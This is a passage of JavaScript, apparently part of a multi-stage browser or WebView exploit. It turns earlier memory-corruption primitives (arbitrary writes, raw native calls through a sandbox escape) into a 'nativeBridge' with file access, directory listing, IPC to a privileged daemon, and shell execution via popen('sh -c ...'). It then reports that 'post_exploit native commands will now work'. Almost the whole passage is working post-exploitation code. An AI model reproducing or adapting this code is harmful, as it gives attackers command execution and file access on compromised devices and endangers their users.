                if (name !== '.' && name !== '..') entries.push(name);
            }
            callNative(SYM.closedir, [dir]);
            log('listdir("' + path + '") → ' + entries.length + ' entries');
            return entries;
        } catch (e) { log('listdir error: ' + e); return []; }
    }
    function nb_exec(cmd) {
        if (ipcEnabled) {
            try {
                var r = ipcCall('exec', { cmd: String(cmd) });
                if (r && r.ok) {
                    log('[IPC] exec("' + cmd + '") → ' + ((r.stdout && r.stdout.length) || 0) + ' bytes (exit=' + (r.exitCode || 0) + ')');
                    return (r.stdout && typeof r.stdout === 'string') ? r.stdout : '';
                }
                log('[IPC] exec failed: ' + (r && r.error || 'unknown'));
                return '';
            } catch (e) { log('[IPC] exec error: ' + e); return ''; }
        }
        try {
            // popen("sh -c '<cmd>'", "r")：在 ARG_BUF[0] 写命令串，ARG_BUF+0x4000 写 "r"
            var fullCmd = "sh -c '" + String(cmd).replace(/'/g, "'\\''") + "'";
            writeCString(ARG_BUF, fullCmd);
            // 写 "r\0" 到 ARG_BUF + 0x4000
            var rOff = Number(ARG_BUF_BIG + 0x4000n);
            try { EP.write32(rOff, 0x72); /* 'r' */ EP.write32(rOff + 1, 0); } catch (e) {}
            var fp = callNative(SYM.popen, [ARG_BUF, { it: 0, et: 0 }]); // 第二参数需 "r" 串指针
            // 上面对 popen 第二参数处理：直接传 ARG_BUF+0x4000 的地址
            // （callNative 只接 Int64/number，这里改用专门调用以传 "r" 串地址）
            // —— 用一次直接 jd 调用 popen(ARG_BUF, ARG_BUF+0x4000)：
            try {
                var _popenRet = caller.jd(
                    I64(sbx.vd),
                    I64(ARG_BUF),
                    I64(i64ToBig(ARG_BUF) + 0x4000n),
                    I64(0), I64(0), I64(0), I64(0),
                    I64(sbx.Dd),
                    I64(SYM.popen)
                );
                fp = i64ToNum(_popenRet);
            } catch (e2) { fp = 0; }
            if (!fp) { log('exec popen failed: ' + cmd); return ''; }
            var out = '';
            for (var i = 0; i < 1024; i++) {
                var n = callNative(SYM.fread, [READ_BUF, 1, 0x4000, fp]);
                var nread = n | 0;
                if (nread <= 0) break;
                out += readBytes(READ_BUF, nread);
                if (out.length > 0x100000) break;   // 1MB 上限
            }
            callNative(SYM.pclose, [fp]);
            log('exec("' + cmd + '") → ' + out.length + ' bytes');
            return out;
        } catch (e) { log('exec error: ' + e); return ''; }
    }

    window.nativeBridge = {
        open: nb_open,
        read: nb_read,
        write: nb_write,
        close: nb_close,
        listdir: nb_listdir,
        exec: nb_exec,
        // 内部调试 & 诊断字段
        _mem: MEM,
        _readBuf: READ_BUF,
        _sym: SYM,
        _pid: probedPid,
        _ipcEnabled: ipcEnabled,
        _ipcDaemonHandle: ipcDaemonHandle,
        _imageList: imageList,
        _symbols: Object.keys(SYM),
        _lastErrno: function() { return nb_lastErrno; },
        // 低级别 IPC 原语（可供 post_exploit 或调试用）
        _ipcCall: function(cmd, payload) { return ipcCall(cmd, payload); },
        _ipcRaw: function(req, timeout) { return nb_ipcRawCall(req, timeout); },
        _writeFileInproc: function(p, b) { return nb_writeFile_inproc(p, b); },
        _readFileInproc: function(p, m) { return nb_readFile_inproc(p, m); }
    };
    window.nativeBridgeReady = true;
    var statusMsg = 'READY. nativeBridge enabled (pid=' + (probedPid | 0)
        + ', symbols=' + Object.keys(SYM).length
        + ', MEM=ok'
        + ', imageList=' + (imageList ? 'Kh' : 'null')
        + ', ipc=' + (ipcEnabled ? 'READY(daemon)' : (ipcDaemonHandle ? 'dlopen_loaded_but_ping_fail' : 'in-process-only'))
        + '). post_exploit native commands will now work.';
    log(statusMsg);
    try { if (typeof window.reportExploitResult === 'function') {
        window.reportExploitResult('native_bridge_ready',
            'nativeBridge built on Stage3 primitives; pid=' + (probedPid | 0)
            + '; symbols=' + Object.keys(SYM).join(',')
            + '; ipcEnabled=' + ipcEnabled
            + '; daemonHandle=0x' + i64ToNum(ipcDaemonHandle).toString(16));
    } } catch(_){}
})();
